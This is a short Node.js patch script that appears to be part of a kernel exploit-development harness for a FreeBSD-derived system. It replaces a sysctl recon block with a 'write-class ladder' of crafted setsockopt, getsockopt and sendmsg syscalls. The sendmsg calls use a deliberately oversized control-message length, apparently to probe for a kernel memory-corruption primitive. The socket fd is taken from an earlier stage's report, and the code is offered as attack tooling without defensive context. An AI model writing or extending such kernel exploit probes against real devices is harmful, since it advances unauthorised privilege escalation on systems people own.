#!/usr/bin/env node
'use strict';
// O1 (brief 4 section 6): socket present -> Boot 8 = the P1 write-class
// ladder, benign-first: setsockopt(IP_OPTIONS) echo, then the
// sendmsg(msg_controllen > cmsg_len) canary pair. sys numbers: setsockopt
// 105 = core.js 0x69, sendmsg 133 = core.js 0x85, getsockopt 118 =
// core.js 0x76; IP_OPTIONS = 1 per FreeBSD netinet/in.h. FDs = PATCHED AT
// HARVEST from the v6c report (the sock4 ret = the fd). The kern10 block
// swaps out (banked across 8 boots, zero marginal info).
const { finish, load, applyPatch, verify } = require('./_variantlib.js');
let src = load();
// HARVEST: set these from the v6c report (the sock4 ret)
const P1_FD = 3; // <- PATCH ME at harvest
const kernOld = [
  '  const kern_nodes = [1, 2, 3, 4, 10, 20, 21, 22, 23, 24];',
  '  for (let i = 0; i < kern_nodes.length; i++) {',
  "    krecon_probe([1, kern_nodes[i]], 'kern' + kern_nodes[i]);",
  '    krecon_str();',
  '  }',
].join('\n');
const o1New = [
  "  // O1: P1 write-class ladder (the fd from v6c's sock4 ret)",
  '  const ctlbuf = malloc(0x40);',
  '  write32(ctlbuf, 0x2b); // a canary option length',
  "  krecon_req(SYSCALL.setsockopt, [P1_FD, 0, 1, ctlbuf, 4], { kind: 'val', name: 'ipopt_set' }); krecon_str();",
  '  const optlen = malloc(8);',
  '  write64(optlen, 0x40);',
  "  krecon_req(SYSCALL.getsockopt, [P1_FD, 0, 1, ctlbuf, optlen], { kind: 'val', name: 'ipopt_echo' }); krecon_str();",
  '  const cmsg = malloc(0x40);',
  '  write32(cmsg, 0x1c); write32(cmsg + 4, 41); write32(cmsg + 8, 4);',
  '  const mh = malloc(0x80);',
  '  write64(mh + 0x10, cmsg); write64(mh + 0x18, 0x20);',
  "  krecon_req(SYSCALL.sendmsg, [P1_FD, mh, 0], { kind: 'val', name: 'cmsg_canary' }); krecon_str();",
  '  write64(mh + 0x18, 0x28); // msg_controllen > cmsg_len by design',
  "  krecon_req(SYSCALL.sendmsg, [P1_FD, mh, 0], { kind: 'val', name: 'cmsg_over' }); krecon_str();",
].join('\n');
src = applyPatch(src, kernOld, o1New, 'kern block -> O1');
finish(src.split('\n'));
verify();
